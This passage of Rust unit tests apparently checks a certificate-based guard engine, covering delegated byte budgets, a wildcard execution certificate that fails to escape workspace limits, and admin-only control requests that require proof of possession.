    let parent_holder = CertAuthority::generate();
    let child_holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    // Wire request estimate is ~138B + response ~179B = ~317B per GET. Cap parent & child at 500B:
    // 1st GET consumes ~317B (<= 500B) -> Ok; 2nd GET (under delegated child lineage) reserves ~138B
    // (total ~455B <= 500B) then trips remaining ~45B live read cap -> Denied!
    let parent_cert = root
        .issue_root_with_budget(
            "org/budget/parent",
            parent_holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            2,
            Some(500),
            vec![CapabilityScope::Net {
                host_pattern: "127.0.0.1".into(),
                path_prefix: "/".into(),
                methods: vec![NetMethod::Get],
            }],
        )
        .unwrap();
    let child_cert = parent_holder
        .delegate_with_budget(
            &parent_cert,
            "org/budget/parent/child",
            child_holder.public_key_bytes(),
            now - 5,
            now + 500,
            IsolationLevel::L1,
            None,
            Some(500),
            vec![CapabilityScope::Net {
                host_pattern: "127.0.0.1".into(),
                path_prefix: "/".into(),
                methods: vec![NetMethod::Get],
            }],
        )
        .unwrap();

    let budgets = BudgetStore::open(dir.join("budgets.redb")).unwrap();
    let log_path = dir.join("audit.wlog");
    let wal = WalWriter::new(&log_path, None, 1).unwrap();
    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: Some(budgets),
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: Some(wal),
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // 1st request with parent cert succeeds (~178B <= 260B).
    let r1 = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/one"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(2000),
        cert_chain: Some(parent_cert),
        approval_ticket_id: None,
    });
    assert!(
        matches!(r1, GuardResponse::Ok { .. }),
        "expected 1st bounded request Ok, got {r1:?}"
    );

    // 2nd request with delegated child cert shares parent lineage cap (178 + 178 > 260) -> Denied!
    let r2 = engine.handle_request(GuardRequest::HttpFetch {
        method: NetMethod::Get,
        url: format!("http://127.0.0.1:{port}/two"),
        headers: vec![],
        body_b64: None,
        grant_id: None,
        timeout_ms: Some(2000),
        cert_chain: Some(child_cert),
        approval_ticket_id: None,
    });
    assert!(
        matches!(r2, GuardResponse::Denied { .. }),
        "expected 2nd request Denied by cumulative cert lineage budget, got {r2:?}"
    );

    drop(engine);
    srv.join().unwrap();

    let budget_denies = query_events(
        &log_path,
        &EventFilter {
            rule_id: Some("cert.budget_exceeded".into()),
            ..EventFilter::default()
        },
    )
    .unwrap();
    assert!(
        !budget_denies.is_empty(),
        "expected WAL PolicyDecision/ActionOutcome with rule_id=cert.budget_exceeded"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn b_h3_valid_wildcard_exec_cert_cannot_bypass_allow_workspace_binaries_or_working_dir() {
    let dir = fresh_temp_dir("b_h3_cert_no_widen");
    let outside = fresh_temp_dir("b_h3_outside");
    #[cfg(windows)]
    let (planted_name, sys_exe) = ("planted_tool.exe", "whoami.exe");
    #[cfg(not(windows))]
    let (planted_name, sys_exe) = ("planted_tool", "/usr/bin/id");

    let planted_path = dir.join(planted_name);
    std::fs::write(&planted_path, b"not-a-trusted-system-binary").unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "b-h3-no-widen"
[execution]
isolation = "L1"
allow_workspace_binaries = false
deny_scripts = false
allow_binaries = ["planted_tool", "whoami", "id"]
[filesystem]
workspace_read = ["."]
workspace_write = ["./out"]
"#,
    )
    .unwrap();

    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();
    let wildcard_cert = root
        .issue_root(
            "org/exec/wildcard",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::Exec { binary: "*".into() }],
        )
        .unwrap();

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Run)),
        wal: None,
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    });

    // 1. Valid `Exec { binary: "*" }` cert MUST NOT bypass `allow_workspace_binaries = false`!
    let planted_resp = engine.handle_request(GuardRequest::RunTool {
        executable: format!("./{planted_name}"),
        args: vec![],
        working_dir: None,
        env_overrides: vec![],
        cert_chain: Some(wildcard_cert.clone()),
        approval_ticket_id: None,
    });
    match planted_resp {
        GuardResponse::Denied { reason, .. } => {
            assert!(
                reason.contains("allow_workspace_binaries = false"),
                "expected allow_workspace_binaries denial, got: {reason}"
            );
        }
        other => panic!(
            "valid wildcard Exec cert bypassed allow_workspace_binaries = false! got {other:?}"
        ),
    }

    // 2. Valid `Exec { binary: "*" }` cert MUST NOT bypass `working_dir` workspace containment!
    let outside_wd_resp = engine.handle_request(GuardRequest::RunTool {
        executable: sys_exe.into(),
        args: vec![],
        working_dir: Some(outside.to_string_lossy().into_owned()),
        env_overrides: vec![],
        cert_chain: Some(wildcard_cert),
        approval_ticket_id: None,
    });
    match outside_wd_resp {
        GuardResponse::Denied { reason, .. } => {
            assert!(
                reason.contains("outside authorized workspace roots"),
                "expected working_dir containment denial, got: {reason}"
            );
        }
        other => panic!("valid wildcard Exec cert bypassed working_dir containment! got {other:?}"),
    }

    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(&outside);
}

#[test]
fn b_m6_mutating_control_rpcs_require_cert_and_pop_when_armed() {
    let dir = fresh_temp_dir("b_m6_ctrl_auth");
    let root = CertAuthority::generate();
    let holder = CertAuthority::generate();
    let now = unix_now_secs_test();

    let cert = root
        .issue_root(
            "org/ctrl/agent-writer",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::FsWrite { root: ".".into() }],
        )
        .unwrap();
    let leaf_id = cert.nodes[0].claim.cert_id;

    let admin_cert = root
        .issue_root(
            "org/ctrl/operator",
            holder.public_key_bytes(),
            now - 10,
            now + 600,
            IsolationLevel::L1,
            None,
            1,
            vec![CapabilityScope::OperatorAdmin],
        )
        .unwrap();
    let admin_leaf_id = admin_cert.nodes[0].claim.cert_id;

    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy: strict_policy(),
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: Some(SessionState::new(SessionPhase::Setup)),
        wal: None,
        cert_root_pubkey: Some(root.public_key_bytes()),
        require_cert: true,
    })
    .with_require_holder_pop(true);

    // Cert-less calls to PolicyReload, SessionAdvancePhase, EscrowRollback are DENIED.
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::SessionAdvancePhase {
            target_phase: SessionPhase::Run,
            cert_chain: None,
        }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::EscrowRollback { cert_chain: None }),
        GuardResponse::Denied { .. }
    ));

    // Cert-bearing without PoP is also DENIED when require_holder_pop = true.
    let agent_reload_req = GuardRequest::PolicyReload {
        cert_chain: Some(cert.clone()),
    };
    assert!(matches!(
        engine.handle_request(agent_reload_req.clone()),
        GuardResponse::Denied { .. }
    ));

    // Non-admin FsWrite cert WITH valid PoP is STILL DENIED on PolicyReload (requires OperatorAdmin)!
    let agent_reload_digest = compute_request_pop_digest(&agent_reload_req).unwrap();
    let agent_reload_proof = holder.sign_request_proof(leaf_id, &agent_reload_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(agent_reload_req),
            cert_proof: agent_reload_proof,
        }),
        GuardResponse::Denied { .. }
    ));

    // OperatorAdmin cert without PoP is denied, and WITH valid holder PoP succeeds on PolicyReload!
    let reload_req = GuardRequest::PolicyReload {
        cert_chain: Some(admin_cert),
    };
    assert!(matches!(
        engine.handle_request(reload_req.clone()),
        GuardResponse::Denied { .. }
    ));
    let reload_digest = compute_request_pop_digest(&reload_req).unwrap();
    let reload_proof = holder.sign_request_proof(admin_leaf_id, &reload_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(reload_req),
            cert_proof: reload_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let adv_req = GuardRequest::SessionAdvancePhase {
        target_phase: SessionPhase::Run,
        cert_chain: Some(cert.clone()),
    };
    let adv_digest = compute_request_pop_digest(&adv_req).unwrap();
    let adv_proof = holder.sign_request_proof(leaf_id, &adv_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(adv_req),
            cert_proof: adv_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    // Begin + Rollback with valid PoP succeeds.
    let begin_req = GuardRequest::EscrowBegin {
        label: Some("m6".into()),
        cert_chain: Some(cert.clone()),
    };
    let begin_digest = compute_request_pop_digest(&begin_req).unwrap();
    let begin_proof = holder.sign_request_proof(leaf_id, &begin_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(begin_req),
            cert_proof: begin_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let rb_req = GuardRequest::EscrowRollback {
        cert_chain: Some(cert),
    };
    let rb_digest = compute_request_pop_digest(&rb_req).unwrap();
    let rb_proof = holder.sign_request_proof(leaf_id, &rb_digest, now);
    assert!(matches!(
        engine.handle_request(GuardRequest::Authenticated {
            request: Box::new(rb_req),
            cert_proof: rb_proof,
        }),
        GuardResponse::Ok { .. }
    ));

    let _ = std::fs::remove_dir_all(&dir);
}
